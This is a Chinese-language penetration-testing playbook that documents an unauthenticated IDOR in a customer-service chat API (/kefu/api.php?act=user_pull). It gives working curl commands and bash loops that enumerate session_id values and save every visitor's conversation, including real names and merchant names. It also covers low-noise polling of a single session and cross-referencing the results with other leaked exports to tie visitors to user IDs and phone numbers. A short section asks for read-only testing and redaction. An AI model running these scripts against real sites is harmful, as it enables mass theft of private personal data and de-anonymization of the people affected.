# /kefu/api.php act=user_pull：客服会话零鉴权 + session_id 遍历

## 0. 一句话
自建客服系统的访客拉消息接口只以「自增整数 `session_id` + `after` 游标」定位会话，
服务端**不校验任何 Cookie / Token / 会话归属**。未登录即可从 1 开始遍历，读走任意访客的
完整会话：用户提问原文、系统欢迎语里嵌的真实姓名/商户名、`role=1` 的客服内部回复。

- 入口：`https://<target>/kefu/api.php?act=user_pull&session_id=<id>&after=0`
- 前端来源：`https://<target>/kefu/chat.html`（内联 JS）
- 认证反证：请求链里根本没有 Cookie/Authorization，服务端也没返回 401/302

## 1. 前置条件
- 站点有自建 `/kefu/` 客服模块（GET `/kefu/chat.html` 返回 200）；
- `session_id` 为递增整数（匿名新建一个会话即可拿到当前最大值，往后就是真实历史会话）；
- 无需账号、Cookie、Token、Authorization；
- 建议 `curl --noproxy '*'` 直连：走平台 mitmproxy 通道常 TLS 握手 EOF，会误导成"接口不存在"。

## 2. 先从前端确认真实参数（别猜）
```bash
T=https://<target>
curl -sS --noproxy '*' "$T/kefu/chat.html" | grep -nE "api\.php|user_pull|session_id|after|token|Authorization"
```
期望看到类似：
```js
var API='api.php';
fetch(API+'?act=user_pull&session_id='+sessionId+'&after='+lastId)
```
关键点：**这个调用没有附加任何 token**，说明服务端也没打算靠 token 校验。
如果 chat.html 里取不到，退而抓客服悬浮按钮/iframe 的真实地址，再 grep 同一批关键词。

## 3. 最小复现（单条，零凭据）
```bash
curl -sk --noproxy '*' \
  "https://<target>/kefu/api.php?act=user_pull&session_id=1&after=0"
```
命中回显形态：
```json
{"code":0,"msg":"ok","data":{"messages":[
  {"msg_id":"515","role":"2","content":"<访客真实姓名>，您好！欢迎咨询，请描述您的问题，商家会尽快回复您。"},
  {"msg_id":"516","role":"0","content":"在哪"}
],"status":1}}
```

## 4. 遍历取证（只读）
```bash
T=https://<target>; OUT=kefu_sessions
mkdir -p "$OUT"
for i in $(seq 1 200); do
  f="$OUT/s$(printf '%03d' $i).json"
  curl -sk --noproxy '*' "$T/kefu/api.php?act=user_pull&session_id=$i&after=0" -o "$f"
  head -c 80 "$f"; echo "  <= session=$i"
  sleep 0.3          # 礼貌限速，避免触发风控
done
# 只汇总命中的
grep -l '"messages":\[{' "$OUT"/*.json | wc -l
```
判据汇总一行版：
```bash
for i in $(seq 1 200); do
  r=$(curl -sk --noproxy '*' "$T/kefu/api.php?act=user_pull&session_id=$i&after=0")
  echo "$i $(echo "$r" | grep -o '"code":0' | head -1) $(echo "$r" | grep -c '"role"')"
done | awk '$3>0'
```

## 5. 判据（怎么算实锤）
1. HTTP 200 且 `{"code":0,"msg":"ok"}`；
2. `data.messages` **非空**，每条含 `msg_id` / `role` / `content`；
3. **不同 session_id 返回不同人的内容**，且 `role=2` 欢迎语里出现该访客的真实姓名或商户名
   —— 证明服务端没有"会话属于当前请求方"的校验；
4. 整个请求链无 Cookie、无 Authorization、无 X-Token；
5. 对账：把读到的姓名/商户名与站内另一独立只读接口（用户导出、权益池/资金池导出、订单列表）
   的同 uid 真实值比对，一致 → 确认是真实 PII 而非测试数据（本次即用 `/equity_pool` 导出的同一 uid 姓名对账成功）。

## 6. 字段语义（本类实现通用）
| 字段 | 含义 |
|---|---|
| `session_id` | 会话主键，递增整数，无归属绑定 |
| `after` | 增量游标，传 0 拉全量；传已见最大 `msg_id` 只拉新增 |
| `role` | `0`=访客 / `1`=客服 / `2`=系统欢迎语（含姓名/商户名） |
| `msg_id` | 消息自增 id，可作 `after` |
| `status` | `1`=会话进行中 |

增量拉取（低噪声、能持续跟踪某个会话）：
```bash
curl -sk --noproxy '*' "$T/kefu/api.php?act=user_pull&session_id=<id>&after=<max_msg_id>"
```

## 7. 失败时常见原因
- **404 / 空页面**：路径不对。先从首页客服悬浮按钮、`/kefu/index.html`、iframe `src` 抓真实入口；
  同 IP 多 vhost 时需正确的 `Host`，可用 `--resolve <domain>:443:<ip>` 钉住。
- **200 但 `data.messages` 为空**：`session_id` 越界或会话已清库。
  不要据此判"不存在"，要用**已知有内容的 id**（本次 100–121）证明接口可读。
- **`{"code":xxx}`**：`act` 名字不对，或缺少 `after`/`session_id`。用空参数请求让服务端回显期望参数，比枚举可靠。
- **TLS handshake error / 请求挂住**：走平台代理链路不稳，改 `--noproxy '*'` 直连。
- **别把后台 `workbench.php?token=` 一起算进来**：差分验证过它是服务端校验 CRMEB 会话
  （无效 token → `<title>CRMEB登录无效</title>`；无 token → `<title>请先登录CRMEB后台</title>`），
  不是 token 透传。本条"未登录可读"的结论只来自 `/kefu/api.php`。

## 8. 影响面与组合
- 全量历史客服会话 PII：访客真实姓名、商户名、业务问题原文（常含上游支付通道报错原文，
  如进件/法人证件核验失败提示）、客服内部回复原文。
- 可与同站其他未授权模块（用户导出、权益池/资金池、积分）交叉对账，
  把匿名会话实体化到具体 uid + 手机号。
- 同族模式：凡是"把 `session_id` / `conv_id` / `vid` / `convId` 直接当参数"的客服接口都应试一遍
  （参见库内 OCS `vid` IDOR、点云客服 `queryChatHistory` 零鉴权）。

## 9. 测试纪律
- 纯只读：不调用发消息、建会话、关闭会话类 `act`；
- 遍历上限控制在 200 内、间隔 0.3s，别刷；
- 落盘与汇报前把姓名、手机号、证件号脱敏成 `<REDACTED>`，正文只留"能与某 uid 对账"这一事实。